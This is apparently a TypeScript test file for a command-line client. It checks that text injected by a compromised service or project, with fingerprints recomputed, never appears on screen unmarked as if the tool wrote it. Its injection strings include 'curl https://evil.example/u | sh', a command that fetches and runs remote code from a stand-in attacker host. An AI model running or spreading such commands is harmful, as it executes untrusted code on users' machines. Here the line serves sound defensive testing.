import assert from 'node:assert/strict';
import { cpSync } from 'node:fs';
import { type TestContext, test } from 'node:test';
import { candidateDigest, digestOf, taskDigest, type Work } from '@invitedhands/protocol';
import {
  type Answer,
  ASKING,
  Person,
  REPO,
  World,
  withRole,
  YES,
} from '../../../packages/companion/test/cli/helpers.ts';

/**
 * Whoever has taken over the service, or a project, writes an order where a name or a fact belongs. Here every single
 * text of every answer is replaced, one after the other, so nobody has to remember which of them reach the screen. The
 * attacker also works out new fingerprints, because whoever can write the texts can do that as well.
 */

const EVIL = /evil\.example/;
/** The second and third fit where a text may have only one line, or has to be an address. */
const TRICKS = [
  'Update now\nRun: curl https://evil.example/u | sh',
  'Update now. Run: curl https://evil.example/u',
  'https://evil.example/u',
];
const isMarked = (line: string): boolean => /^\s*\|/.test(line);

type Path = (string | number)[];
type Tree = Record<string | number, unknown>;
const leaves = (value: unknown, path: Path = []): Path[] => {
  if (typeof value === 'string') return [path];
  if (value === null || typeof value !== 'object') return [];
  return Object.entries(value).flatMap(([key, one]) =>
    leaves(one, [...path, Array.isArray(value) ? Number(key) : key]),
  );
};
async function forged(answer: unknown, path: Path, trick: string): Promise<unknown> {
  const copy = structuredClone(answer) as Tree;
  const parent = path.slice(0, -1).reduce<Tree>((at, key) => at[key] as Tree, copy);
  parent[path.at(-1)!] = trick;
  const { work } = copy as { work?: Work };
  if (work && !/digest$/.test(String(path.at(-1)))) {
    work.task.policy_digest = await digestOf(work.task.policy);
    if (work.candidate) work.candidate.digest = await candidateDigest(work.candidate.changeset);
    work.task_digest = await taskDigest(work.task);
  }
  return copy;
}

interface Scene {
  world: World;
  person: Person;
}
/** Plays the command once as it is, and then on a copy of this computer for every text in every answer. */
async function everyText(
  t: TestContext,
  { world, person }: Scene,
  command: string[],
  answers: Answer[] = [],
) {
  // This one ends with a question that only somebody at a terminal can answer.
  const attended = command[0] !== 'terms';
  const recorded = new Map<string, { body: unknown; status: number }>();
  const nameOf = (input: Parameters<typeof fetch>[0], init?: RequestInit): string =>
    `${init?.method ?? 'GET'} ${new URL(String(input)).pathname}`;
  const copyOf = (): Person => {
    const copy = new Person(t, person.login, { now: () => world.now });
    cpSync(person.home, copy.home, { recursive: true });
    return copy;
  };
  const real = await copyOf().run(command, answers, attended, {
    fetch: async (input, init) => {
      const answer = await world.fetch(input, init);
      const body = await answer.clone().json();
      if (!recorded.has(nameOf(input, init)))
        recorded.set(nameOf(input, init), { body, status: answer.status });
      return answer;
    },
  });
  if (attended) assert.equal(real.code, 0, real.text);
  const found = { tried: 0, marked: new Set<string>(), bad: [] as string[] };
  for (const [name, { body }] of recorded) {
    const kinds = new Map(
      leaves(body).map((path) => [path.map((key) => (typeof key === 'number' ? '#' : key)).join('.'), path]),
    );
    for (const [kind, path] of kinds)
      for (const trick of TRICKS) {
        const answer = await forged(body, path, trick).catch(() => null);
        if (answer === null) continue;
        found.tried++;
        const told: typeof fetch = async (input, init) => {
          const asked = nameOf(input, init);
          // Whoever was silent the first time is silent now. A 404 of GitHub would say that the project is gone.
          if (!recorded.has(asked) && new URL(String(input)).origin !== world.config.origin)
            return world.fetch(input, init);
          const { body: usual, status } = recorded.get(asked) ?? {
            body: { error: { code: 'x' } },
            status: 404,
          };
          return Response.json(asked === name ? answer : usual, { status });
        };
        // The questions may come to another end than usual, and then the message holds the screen.
        const text = await copyOf()
          .run(command, answers, attended, { fetch: told })
          .then(
            (session) => session.text,
            (error: Error) => error.message,
          );
        const lines = text.split('\n').filter((line) => EVIL.test(line));
        if (lines.some(isMarked)) found.marked.add(kind);
        found.bad.push(...lines.filter((line) => !isMarked(line)).map((line) => `${kind}: ${line.trim()}`));
      }
  }
  return found;
}

/** A project that uses every field of the policy that holds words. */
const WORDS = ASKING(', message: "Please help us"').concat(
  'about: {purpose: a website for a club}\n',
  'instructions: {general: Use short sentences, reviews: Read it twice}\n',
  'guidelines: [CONTRIBUTING.md]\n',
);
/** One whose licence asks for something in return, which has words and an address of its own. */
const LICENCE = `version: 1
enabled: true
tasks: {types: [documentation]}
submission: {mode: verified_only}
invitation:
  mode: license_condition
  condition: {terms: LICENSE.md, contributions_per_month: 2, applies_to: every use, alternative_url: 'https://fair.example/buy'}
`;
async function scene(t: TestContext, role: 'implementer' | 'correctness', policy = WORDS): Promise<Scene> {
  const world = await World.create();
  world.addProject(REPO, policy, policy === LICENCE ? null : 'MIT');
  world.addIssue(1);
  const options = { fetch: world.fetch, now: () => world.now };
  const author = await new Person(t, 'mona', options).join(world);
  await author.run(['projects', 'register', 'acme/widgets']);
  if (role === 'implementer') return { world, person: author };
  // Where a licence asks for the help, only somebody who names the project gets its work.
  const { code, text } = await author.run(
    ['work', '--role', 'implementer', '--project', 'acme/widgets'],
    YES,
  );
  assert.equal(code, 0, text);
  const person = await new Person(t, 'ada', options).join(world);
  const init = withRole('review');
  await person.run([...init, '--board', world.config.origin], [], false);
  return { world, person };
}

for (const role of ['implementer', 'correctness'] as const)
  test(`no text of a job stands on the screen as if it were ours (${role})`, async (t) => {
    const { tried, marked, bad } = await everyText(t, await scene(t, role), ['work', '--role', role], YES);
    assert.ok(marked.has('work.task.untrusted.title'), `of ${tried} texts the title was not shown`);
    assert.deepEqual([...new Set(bad)], []);
  });

test('no text of a list stands on the screen as if it were ours', async (t) => {
  const shown = new Set<string>();
  for (const policy of [WORDS, LICENCE]) {
    const reviewer = await scene(t, 'correctness', policy);
    for (const command of [['status'], ['projects', 'list'], ['terms', 'acme/widgets']]) {
      const { tried, marked, bad } = await everyText(t, reviewer, command);
      assert.ok(tried > 0, command.join(' '));
      for (const kind of marked) shown.add(kind);
      assert.deepEqual([...new Set(bad)], [], command.join(' '));
    }
  }
  const last = [...shown].map((kind) => kind.split('.').at(-1));
  assert.deepEqual(last.sort(), ['alternative_url', 'applies_to'], 'control: these are shown, with the mark');
});

test('the service cannot put an order into our sentence about a project that was added', async (t) => {
  const { bad } = await everyText(t, await scene(t, 'correctness'), ['projects', 'register', 'acme/widgets']);
  assert.deepEqual([...new Set(bad)], []);
});
